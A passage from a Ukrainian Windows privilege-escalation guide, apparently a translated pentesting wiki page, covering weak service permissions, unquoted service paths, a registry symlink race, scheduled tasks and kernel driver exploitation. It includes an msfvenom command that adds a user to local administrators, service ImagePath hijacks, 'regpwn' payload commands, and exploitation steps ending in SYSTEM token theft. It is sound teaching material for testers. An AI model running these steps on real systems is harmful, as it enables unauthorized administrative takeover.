2. Перевірте, чи можна записувати до бінарного файлу, за допомогою `icacls <path>`.
3. Замініть бінарний файл служби корисним навантаженням або дійсним шкідливим бінарним файлом служби.
4. Перезапустіть службу за допомогою `sc stop <service_name> && sc start <service_name>` (або дочекайтеся перезавантаження чи запуску тригера служби).

Корисні засоби автоматизованої перевірки:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Якщо звичайний користувач не може перезапустити службу, перевірте, чи запускається вона автоматично під час завантаження, чи має дію у разі збою, яка повторно запускає її, або чи можна опосередковано активувати її за допомогою програми, що нею користується.

Файл EXE служби, доступний для запису, усе ще може бути заблокований її запущеним процесом. Якщо **служба .NET Framework** має доступний для запису суміжний `<service>.exe.config`, некоректна конфігурація може спричинити збій CLR під час наступного перезапуску, звільнивши EXE до запуску `Main()`. Після завершення процесу двійковий файл можна замінити; виконання все одно залежить від наступного запуску служби. Це альтернатива [перехопленню конфігурації AppDomainManager](dll-hijacking/index.html), яке використовує доступний для запису файл конфігурації без заміни EXE. Для заміни двійкового файлу також потрібен доступ на запис до EXE, а заміні з керованим кодом потрібна коректна конфігурація для запуску.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Дозволи на зміну розділів реєстру служб

Перевірте, чи можете ви змінювати будь-який розділ реєстру служб.\
Можна **перевірити** свої **дозволи** на **розділ реєстру** служби так:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Початкову перевірку дозволів було сформульовано так:

Слід перевірити, чи мають **Authenticated Users** або **NT AUTHORITY\INTERACTIVE** дозволи `FullControl`. Якщо так, можна змінити бінарний файл, який запускає служба.

Перевірте, чи мають **Автентифіковані користувачі** або **NT AUTHORITY\INTERACTIVE** дозволи на запис до розділу реєстру певної служби. Сам запис ACL не доводить наявність ефективного доступу: мають значення заборонні записи, поточний токен і успадковані дозволи. Права на розділ реєстру відрізняються від прав `SERVICE_CHANGE_CONFIG` і `SERVICE_START` для об’єкта служби. Для підвищення привілеїв також потрібне придатне для використання поле конфігурації служби, спосіб запустити службу та ідентифікатор служби з вищими привілеями. Див. довідкові матеріали Microsoft: [права доступу до розділів реєстру](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) і [права доступу до служб](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Щоб змінити шлях до виконуваного двійкового файла:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Гонка символьних посилань реєстру для довільного запису значення HKLM (ATConfig)

Деякі функції спеціальних можливостей Windows створюють ключі **ATConfig** для кожного користувача, які згодом копіює процес **SYSTEM** у ключ сеансу HKLM. **Гонка символьних посилань** у реєстрі може перенаправити цей запис із привілеями до **будь-якого шляху HKLM**, створюючи примітив для **запису довільного значення** в HKLM.<sup>[[18]](#references)</sup>

Розташування ключів (наприклад, екранна клавіатура `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` містить список установлених функцій спеціальних можливостей.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` зберігає конфігурацію, якою керує користувач.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` створюється під час входу в систему або переходу на захищений робочий стіл і доступний для запису користувачеві.

Сценарій експлуатації (CVE-2026-24291 / ATConfig):

1. Заповніть значення **HKCU ATConfig** , яке має бути записане процесом SYSTEM.
2. Запустіть копіювання на захищений робочий стіл (наприклад, **LockWorkstation**), що запускає потік брокера AT.
3. **Виграйте гонку** , установивши **oplock** на `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml`; коли спрацює oplock, замініть ключ **HKLM Session ATConfig** на **посилання реєстру** на захищений цільовий ключ HKLM.
4. SYSTEM записує вибране зловмисником значення до перенаправленого шляху HKLM.

Отримавши можливість довільно записувати значення HKLM, перейдіть до LPE, перезаписавши значення конфігурації служб:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/командний рядок)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Виберіть службу, яку може запустити звичайний користувач (наприклад, **`msiserver`**), і запустіть її після запису. **Примітка:** у загальнодоступній реалізації експлойту **робоча станція блокується** під час гонки.

Приклади інструментів (RegPwn BOF / окрема програма):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Дозволи AppendData/AddSubdirectory для розділів реєстру служб

Якщо у вас є цей дозвіл на розділ реєстру, це означає, що **ви можете створювати підрозділи реєстру в ньому**. У випадку служб Windows цього **достатньо для виконання довільного коду:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Шляхи до служб без лапок

Якщо шлях до виконуваного файлу не взято в лапки, Windows намагатиметься виконати кожну його частину до пробілу.

Наприклад, для шляху `C:\Program Files\Some Folder\Service.exe` Windows спробує виконати:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Перелічіть усі шляхи до служб без лапок, за винятком шляхів, що належать вбудованим службам Windows:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

**Ви можете виявити й використати** цю вразливість за допомогою metasploit: `exploit/windows/local/trusted\_service\_path` За допомогою metasploit можна вручну створити двійковий файл служби:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Дії для відновлення

Windows дозволяє користувачам указувати дії, які потрібно виконати в разі збою служби. Цю функцію можна налаштувати так, щоб вона вказувала на двійковий файл. Якщо цей файл можна замінити, можливе підвищення привілеїв. Докладнішу інформацію наведено в [офіційній документації](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>).

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Цілі сценаріїв запланованих завдань

Для ввімкненого завдання, яке запускає `cmd.exe /c` із файлом `.bat` або `.cmd`, перевірте сценарій, указаний у **аргументах дії** , а також `cmd.exe`. Те саме стосується явного аргументу-файлу інтерпретатора, наприклад PowerShell `-File`. Якщо запланований пакетний файл містить буквальний виклик PowerShell `-File`, перевірте також ACL указаного сценарію; змінні, умовні оператори та ланцюжки команд потрібно відстежувати вручну. Сценарій або батьківський каталог, доступний для запису користувачу, що його викликає, може бути передумовою для виконання між обліковими записами лише тоді, коли налаштований суб’єкт завдання відрізняється від користувача-викликача, а завдання справді доходить до цієї дії. ACL, що дозволяє лише додавання, може мати значення для сценаріїв, але попередній `exit` чи інша логіка керування можуть зробити додані рядки недосяжними. Перш ніж заявляти про підвищення привілеїв, перевірте ефективні ACL, [контекст виконання завдання](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), робочий каталог, тригер і політику контролю програм. Під час інвентаризації не слід змінювати сценарій або запускати завдання.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Іменовані потоки в доступних файлах

У NTFS читабельний файл може містити іменований потік `:$DATA`, вміст якого не відображається у звичайному списку каталогів. Для невеликого релевантного набору доступних резервних копій або файлів конфігурації перевірте **назви й розміри** потоків, перш ніж відкривати будь-який вміст; Windows надає доступ до них через [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams), а PowerShell — через [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item). Назва потоку, що натякає на наявність секрету, — лише підказка. Перевірте ефективний доступ до читання файлу, підтримку потоків файловою системою, чи містить потік придатні до використання облікові дані та до якого облікового запису вони справді дають змогу автентифікуватися. Під час звичайного переліку уникайте рекурсивного сканування потоків і виведення їхнього вмісту.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Допоміжні вхідні файли Windows Driver Kit для запланованих завдань

До необов’язкового Windows Driver Kit входить `StandaloneRunner.exe`, який може використовувати файли `command.txt`, `reboot.rsf` і файл проєкту `working\rsf.rsf` із каталогу запуску. Заплановане завдання або служба, що запускає цей допоміжний засіб із привілейованим обліковим записом, може перетворити доступ із низькими привілеями на записування цих вхідних файлів на виконання команд у контексті цього облікового запису, навіть якщо сам виконуваний файл захищений. Переконайтеся, хто саме є привілейованим споживачем, і що **обидва** додаткові файли можна створювати або змінювати; самого виявлення допоміжного засобу недостатньо.

Для запланованого завдання перевірте [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) у його дії та ACL двох шляхів до додаткових файлів. Якщо для завдання не вказано робочий каталог, каталог виконуваного файла — це лише напрямок для перевірки, а не доказ того, звідки завдання читає вхідні файли. Також має виконуватися умова щодо файлу проєкту в робочому каталозі. Перевірте фактичний обліковий запис завдання, а не припускайте, що воно запускається від імені SYSTEM.

## <span class="translation-source-anchor" id="applications"></span>Програми

### <span class="translation-source-anchor" id="installed-applications"></span>Установлені програми

Перевірте **дозволи на двійкові файли** (можливо, один із них можна перезаписати й підвищити привілеї) і на **папки** ([підміна DLL](dll-hijacking/index.html)).

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Шлях відновлення агента Checkmk для Windows

[CVE-2024-0670](https://checkmk.com/werk/16361) стосується старіших агентів Checkmk для Windows, які записували файли команд у `C:\Windows\Temp`, а потім виконували попередньо наявний файл, захищений від запису, якщо заміна не вдавалася. Постачальник виправив проблему у версіях 2.1.0p40, 2.2.0p23, 2.3.0b1 і 2.4.0b1. Перевірте повний рівень установлених виправлень і можливість виконання вразливої операції агента; позначення лише гілки, як-от `2.1`, не дає змоги встановити наявність вразливості. Під час інвентаризації можна перевірити версію, стан служби й дозволи для Temp, не створюючи файлів і не запускаючи команди агента.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>Перевірка служби ADSelfService Plus SAML

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) стосувалася збірки ADSelfService Plus 6210 і старіших; постачальник виправив її у збірці 6211. Це має значення лише тоді, коли SAML SSO **увімкнено або було увімкнено** . Тому запис про встановлений продукт або шлях до служби — це лише підказка, а не висновок про вразливість: перевірте точну збірку, історію конфігурації SAML, мережеву доступність служби та обліковий запис, від імені якого вона працює. Виконання коду через службу успадковує привілеї цього облікового запису; для виконання від імені SYSTEM потрібен екземпляр, запущений від імені SYSTEM. Файл `OfflineBackup_*.ezip`, доступний для читання в каталозі Backup продукту, є окремою підказкою щодо зашифрованої резервної копії, а не доказом наявності придатних облікових даних або цієї вразливості SAML. Під час звичайної інвентаризації зафіксуйте його шлях і права доступу, не розпаковуючи його.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Межі між контролером Jenkins і доменним обліковим записом

На контролері Jenkins під керуванням Windows розрізняйте дозвіл на створення або налаштування завдання та дозвіл на його запуск: [у документації Jenkins зазначено, що це окремі права `Job/Create`, `Job/Configure` і `Job/Build`](https://www.jenkins.io/doc/book/security/access-control/permissions/). Налаштований розклад або віддалений тригер можуть забезпечити інший спосіб запуску збірки, але переконайтеся, що він увімкнений і збірка справді запускається. Виконання відбувається від імені контролера або вибраного агента, а збережені облікові дані можна використати лише тоді, коли завдання має доступ до їхньої області дії. Окремо перевірте доступ до метаданих `JENKINS_HOME`: Jenkins зберігає облікові дані та ключі шифрування у файлах `credentials.xml`, `secrets/hudson.util.Secret` і `secrets/master.key` ([сховище секретів Jenkins](https://www.jenkins.io/doc/developer/security/secrets/)). Сама їхня наявність не розкриває пароль; перевірте **доступ на читання до потрібних файлів** і окремий шлях повторного використання облікового запису, не виводячи секрети у спільний вивід. Якщо цей обліковий запис має право запису до атрибута `scriptPath` об’єкта користувача AD, переконайтеся, що шлях до сценарію доступний для запису, а також що існує реальний вхід до системи або запланований процес, який використовує цей сценарій від імені цільового користувача, перш ніж вважати це виконанням від імені іншого користувача. Для контролю над додатковими групами потрібне окреме підтвердження фактичних прав AD.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Ідентичність самостійно розміщеного агента Azure Pipelines

Для проєкту Azure DevOps Server або Azure Pipelines розрізняйте дозвіл на **створення або редагування** конвеєра та дозвіл на його **постановку в чергу** й використання вибраного пулу агентів; [Microsoft окремо описує дозволи конвеєрів](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) і [авторизацію пулів](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops). Якщо обліковий запис із нижчими привілеями може надіслати крок зі сценарієм і запустити конвеєр на самостійно розміщеному агенті Windows, цей крок виконується від імені [налаштованого облікового запису операційної системи агента](https://learn.microsoft.com/azure/devops/pipelines/agents/agents). Перш ніж стверджувати про перехід до іншого користувача або до SYSTEM, перевірте конкретний конвеєр, обмеження для гілок і ресурсів, авторизований пул, завдання, яке можна запустити, та ідентичність служби агента. Сам факт наявності встановленого агента, ролі в проєкті або доступу на запис до репозиторію є лише приводом для подальшої перевірки; під час пасивного збору даних перевірте дозволи й локальні метадані служби, не запускаючи збірку.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Облікові дані Microsoft Entra Connect Sync

[Microsoft розрізняє](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **обліковий запис служби ADSync**, від імені якого працює служба синхронізації та який має доступ до її бази даних SQL, і **обліковий запис конектора AD DS**, дозволи якого в каталозі залежать від налаштованих функцій синхронізації. Облікові дані конектора зберігаються в цій базі даних у зашифрованому вигляді, а ключовий матеріал [захищений DPAPI від імені облікового запису служби ADSync](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Сам факт наявності встановленої служби синхронізації, групи з назвою, що натякає на права локального адміністратора, або видимості бази даних не підтверджує можливості розшифрувати облікові дані чи підвищити привілеї в домені. Окремо перевірте фактичні права на читання бази даних, доступ до облікового запису служби й ключа, структуру інсталяції та SQL, налаштовану ідентичність конектора і її фактичні привілеї в AD. Під час звичайного збору даних слід показувати лише метадані служб і доступу, а не запитувати чи виводити збережені секрети.

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Дозволи DLL бібліотек підтримки драйверів принтера

Встановлений драйвер принтера може зберігати DLL бібліотек підтримки в `C:\ProgramData` і завантажувати їх у привілейованіший процес друку. Перевірте ACL конкретного каталогу драйвера й DLL, зокрема батьківських каталогів і точок повторного аналізу, навіть якщо доступ до переліку принтерів через WMI заборонений. У випадку [проблеми з драйвером принтера Ricoh CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) повідомлялося про шлях `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [в оригінальному описі](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) йдеться про завантаження DLL процесом `PrintIsolationHost.exe`. Доступ ACL на запис — це лише зачіпка: перевірте ефективний доступ на запис з урахуванням записів заборони, чи встановлено відповідний драйвер і чи завантажує він файл із привілейованим обліковим записом, а також чи виправили цю проблему оновлений драйвер або програма безпеки виробника. Не робіть висновок про вразливість лише за назвою каталогу або версією драйвера.

### <span class="translation-source-anchor" id="write-permissions"></span>Дозволи на запис

Перевірте, чи можете ви змінити якийсь файл конфігурації, щоб прочитати спеціальний файл, або змінити виконуваний файл, який запускатиметься з облікового запису адміністратора (заплановані завдання).

Щоб знайти в системі папки й файли зі слабкими дозволами, виконайте:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Автозавантаження плагінів Notepad++ для закріплення в системі та виконання коду

Notepad++ автоматично завантажує всі DLL плагінів у підкаталогах `plugins`. Якщо доступне портативне встановлення або копія з правом запису, розміщення шкідливого плагіна забезпечить автоматичне виконання коду в `notepad++.exe` під час кожного запуску (зокрема з `DllMain` і зворотних викликів плагіна).

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Запуск під час старту системи

**Перевірте, чи можете ви перезаписати запис реєстру або виконуваний файл, який запускається від імені іншого користувача.**\
**Прочитайте** **цю сторінку** , щоб дізнатися більше про цікаві **місця автозапуску для підвищення привілеїв**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Драйвери

Щодо примітивів пошкодження пам’яті в драйверах і способів їх використання після експлуатації примітива почніть з [індексу досліджень ядра Windows](../../binary-exploitation/windows-kernel-exploitation/README.md). Нижче наведено посилання на гонки під час операцій із файлами та помилки перевірки доступу.

Шукайте можливі **дивні/вразливі драйвери сторонніх виробників**

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Якщо драйвер надає примітив довільного читання/запису в ядрі (що часто трапляється в погано спроєктованих обробниках IOCTL), можна підвищити привілеї, безпосередньо викравши токен SYSTEM із пам’яті ядра.<sup>[[13]](#references)</sup> Покрокова інструкція тут:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Матеріали щодо експлуатації ядра Windows:

Приклад кільцевого буфера в режимі ядра з доступними для запису з користувацького режиму регістрами читання/запису наведено у [варіанті з циклічним потоковим передаванням USB MIDI](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming).

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Для помилок типу «гонитва», коли вразливий виклик відкриває шлях Object Manager, контрольований зловмисником, навмисне сповільнення пошуку (за допомогою компонентів максимальної довжини або глибоких ланцюжків каталогів) може збільшити вікно з мікросекунд до десятків мікросекунд:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>UAF у чергах із безпечним скасуванням, розкриття даних із пулу сторінок і перехід до I/O ring

Деякі ланцюжки LPE ядра Windows можна побудувати на двох окремо слабких помилках: **гонитві життєвого циклу в черзі з безпечним скасуванням** , яка звільняє запит/CBD, поки блокування черги ще утримується, і **розкритті даних через звільнення блокування перед копіюванням** , яке витікає звільненим виділенням із пулу сторінок під час `RtlCopyToUser`.<sup>[[29]](#references)</sup>

Нотатки щодо аудиту та експлуатації:

- **Звільнення під блокуванням із подальшим скасуванням**: шукайте шлях успішного виконання з послідовністю **Acquire -> CompleteRequest/free -> Release** , тоді як шлях скасування виконує **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo**. Якщо шлях успішного виконання доходить до `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` до звільнення блокування CBDQ/CSQ, потік, заблокований на `NtCancelIoFileEx -> IopCsqCancelRoutine`, може згодом продовжити роботу й передати звільнений `PFLT_CALLBACK_DATA` назад у зворотний виклик видалення драйвера.
- **Повторно використайте звільнений об’єкт черги** для виділення такого самого розміру з пулу сторінок, контрольованого зловмисником. Записи черги даних `NPFS` корисні, оскільки їхні вміст і розмір можна контролювати, а потім перевіряти їх операціями читання/перегляду каналу. Якщо звільнений об’єкт містить посилання списку, перезапишіть їх **циклічним списком фальшивих вузлів запитів у пам’яті користувацького режиму** , щоб драйвер повторно обробляв структури запитів, визначені зловмисником, замість завершення на початковій голові списку.
- **Перетворіть передбачуваний запис на потужніший примітив**: якщо фальшивий запит перенаправляє вкладений вказівник контексту, який використовується для записів службових даних (часові мітки / QPC / поля поруч із лічильником посилань), можна отримати запис у ядрі, **адресу якого можна контролювати, але значення — ні** . У такому разі націльтеся на поле **length/size** об’єкта пулу, заповненого спреєм, а не на кінцевий покажчик на код/дані, а потім перебирайте об’єкти спрею, доки пошкоджений об’єкт не забезпечить **читання за межами сторінки з paged pool**.
- **Шаблон розкриття даних із можливістю перегонів**: будь-який системний виклик, що виконує `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)`, є перспективним кандидатом. Надійність зростає, коли зловмисник може збільшити скопійований буфер (наприклад, додавши багато елементів списку/ресурсів, які збільшують кінцевий розмір виділення пам’яті серіалізатором), оскільки довше копіювання розширює вікно для підміни, не обов’язково спричиняючи аварійне завершення роботи системи.
- **Цілі для повторного заповнення, насичені покажчиками**: масиви зареєстрованих буферів **I/O ring** у Windows — чудові цілі для розкриття даних, оскільки розмір їхньої пам’яті в paged pool контролюється зловмисником (`8 * regBufferCnt`), а кожен елемент є покажчиком ядра на `_IOP_MC_BUFFER_ENTRY`. Злийте один із цих масивів, відновіть навколишній `IORING_OBJECT`, а потім пошкодьте **`RegBuffers`** і **`RegBuffersCount`** , щоб наступні операції I/O ring використовували підроблені зловмисником записи та надавали довільне читання/запис у ядрі. Якщо єдиний доступний запис дозволяє записати стабільний байт (наприклад, із `KUSER_SHARED_DATA+0x14`), використайте **перекривні невирівняні записи** , щоб сформувати покажчик користувацького режиму з повторюваних байтів, наприклад `0x0101010101010101`, зіставте його за допомогою `VirtualAlloc`, і розмістіть там підроблений масив зареєстрованих буферів.<sup>[[30]](#references)</sup>

Корисні ознаки для налагодження:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Отримавши довільне читання/запис у ядрі через пошкоджений I/O ring, викрадіть токен SYSTEM, скориставшись стандартною процедурою після отримання примітива:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Примітиви пошкодження пам’яті куща реєстру

Уразливості сучасних кущів реєстру дають змогу формувати детерміновані структури пам’яті, зловживати нащадками HKLM/HKU, доступними для запису, і перетворювати пошкодження метаданих на переповнення paged pool ядра без спеціального драйвера. Дізнайтеся тут про весь ланцюжок:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Плутанина типів у режимі direct у `RtlQueryRegistryValues` через контрольовані зловмисником шляхи

Деякі драйвери приймають шлях до реєстру з користувацького режиму, перевіряють лише, чи є він коректним рядком UTF-16, а потім викликають `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` із `RTL_QUERY_REGISTRY_DIRECT`, передаючи результат у скалярну змінну стека, наприклад `int readValue`. Якщо відсутній `RTL_QUERY_REGISTRY_TYPECHECK`, значення `EntryContext` інтерпретується відповідно до **фактичного** типу в реєстрі, а не до типу, який очікував розробник.

Це створює два корисні примітиви:<sup>[[24]](#references)[[25]](#references)</sup>

- **Плутанина повноважень / оракул**: абсолютний шлях `\Registry\...`, контрольований користувачем, дає змогу драйверу опитувати вибрані зловмисником ключі, розкривати їхню наявність через коди повернення/журнали, а іноді й зчитувати значення, до яких викликач не мав би прямого доступу.
- **Пошкодження пам’яті ядра**: адреса призначення скалярного значення, наприклад `&readValue`, через плутанину типів трактується як `REG_QWORD`, `UNICODE_STRING` або буфер заданого розміру — залежно від типу значення в реєстрі.

Практичні примітки щодо експлуатації:

- **Засіб пом’якшення у Windows 8 і новіших версіях**: якщо запит звертається до **недовіреного куща** із `RTL_QUERY_REGISTRY_DIRECT`, але без `RTL_QUERY_REGISTRY_TYPECHECK`, виклики з ядра завершуються збоєм `KERNEL_SECURITY_CHECK_FAILURE (0x139)`. Щоб зберегти можливість експлуатації, шукайте **ключі в довірених системних кущах, доступні для запису зловмиснику** , замість того щоб розміщувати значення в `HKCU`.
- **Розміщення даних у довіреному кущі**: скористайтеся NtObjectManager, щоб перелічити нащадків `\Registry\Machine`, доступних для запису, а потім повторіть сканування з продубльованим маркером **низького рівня цілісності** , щоб знайти ключі, доступні з ізольованих середовищ:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: прямий запис 8 байтів у 4-байтове значення `int` пошкоджує суміжні дані стека й може частково перезаписати розташований поруч покажчик зворотного виклику/функції.
- **`REG_SZ` / `REG_EXPAND_SZ`**: у режимі direct очікується, що `EntryContext` вказує на `UNICODE_STRING`. Якщо код спочатку завантажує контрольований зловмисником `REG_DWORD` у скалярну змінну стека, а потім повторно використовує той самий буфер для читання рядка, зловмисник контролює `Length`/`MaximumLength` і частково впливає на покажчик `Buffer`, отримуючи частково контрольований запис у ядрі.
- **`REG_BINARY`**: для великих двійкових даних прямий режим трактує перший `LONG` у `EntryContext` як знаковий розмір буфера. Якщо попереднє читання `REG_DWORD` залишає в повторно використаній скалярній змінній **від’ємне** значення, контрольоване зловмисником, наступний запит `REG_BINARY` копіює байти зловмисника безпосередньо поверх сусідніх слотів стека. Часто це найпростіший шлях до повного перезапису вказівника зворотного виклику.

Надійна ознака для пошуку: **різнотипні читання з реєстру в ту саму змінну стека без її повторної ініціалізації**. Шукайте `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, повторно використовувані вказівники `EntryContext` і шляхи виконання, де перше читання з реєстру визначає, чи відбудеться друге.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Зловживання відсутністю FILE_DEVICE_SECURE_OPEN в об’єктах пристроїв (LPE + знищення EDR)

